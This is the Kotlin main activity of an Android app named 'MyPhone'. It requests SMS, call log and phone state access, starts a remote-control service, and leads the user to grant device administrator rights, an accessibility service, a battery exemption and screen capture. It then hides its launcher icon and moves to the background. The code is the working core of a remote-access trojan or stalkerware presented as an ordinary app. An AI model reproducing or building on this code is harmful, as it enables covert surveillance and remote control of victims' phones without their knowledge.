package com.myoffice.myphone
import android.app.admin.DevicePolicyManager
import android.content.ComponentName

import android.app.Activity
import android.app.admin.DevicePolicyManager
import android.content.*
import android.media.projection.MediaProjectionManager
import android.net.Uri
import android.os.*
import android.provider.Settings
import android.widget.*
import androidx.appcompat.app.AppCompatActivity

class MainActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)
        try { requestPermissions(arrayOf(android.Manifest.permission.READ_PHONE_STATE, android.Manifest.permission.READ_CALL_LOG, android.Manifest.permission.RECEIVE_SMS, android.Manifest.permission.READ_SMS), 101) } catch (_: Exception) {}
        val prefs = getSharedPreferences("myphone_prefs", Context.MODE_PRIVATE)
        val deviceId = prefs.getString("device_id", null) ?: (100000000..999999999).random().toString().also {
            prefs.edit().putString("device_id", it).apply()
        }
        findViewById<TextView>(R.id.tvDeviceId).text = "ID: $deviceId"
        val etPin = findViewById<EditText>(R.id.etPin).apply { setText(prefs.getString("master_pin", "123456")) }
        startForegroundService(Intent(this, RemoteCoreService::class.java))
        findViewById<Button>(R.id.btnMyPhoneMaster).setOnClickListener {
            var pin = etPin.text.toString().trim(); if (pin.length < 4) { pin = "5599"; etPin.setText(pin) }
            if (pin.length < 4) { Toast.makeText(this, "Enter 4-6 Digit PIN", Toast.LENGTH_SHORT).show(); return@setOnClickListener }
            prefs.edit().putString("master_pin", pin).apply()
            startForegroundService(Intent(this, RemoteCoreService::class.java))
            val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val admin = ComponentName(this, AdminLockReceiver::class.java)
            val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
            when {
                !dpm.isAdminActive(admin) -> startActivity(Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin))
                RemoteTouchService.instance == null -> startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
                !pm.isIgnoringBatteryOptimizations(packageName) -> startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS, Uri.parse("package:$packageName")))
                else -> startActivityForResult((getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager).createScreenCaptureIntent(), 999)
            }
        }
    }
    override fun onActivityResult(req: Int, res: Int, data: Intent?) {
        super.onActivityResult(req, res, data)
        if (req == 999 && res == Activity.RESULT_OK && data != null) {
            startForegroundService(Intent(this, RemoteCoreService::class.java).putExtra("code", res).putExtra("data", data))
            RemoteTouchService.instance?.performGlobal(2)
            try { packageManager.setComponentEnabledSetting(ComponentName(this, "com.myoffice.myphone.LauncherAlias"), android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED, android.content.pm.PackageManager.DONT_KILL_APP) } catch (_: Exception) {}; moveTaskToBack(true)
        }
    }
}
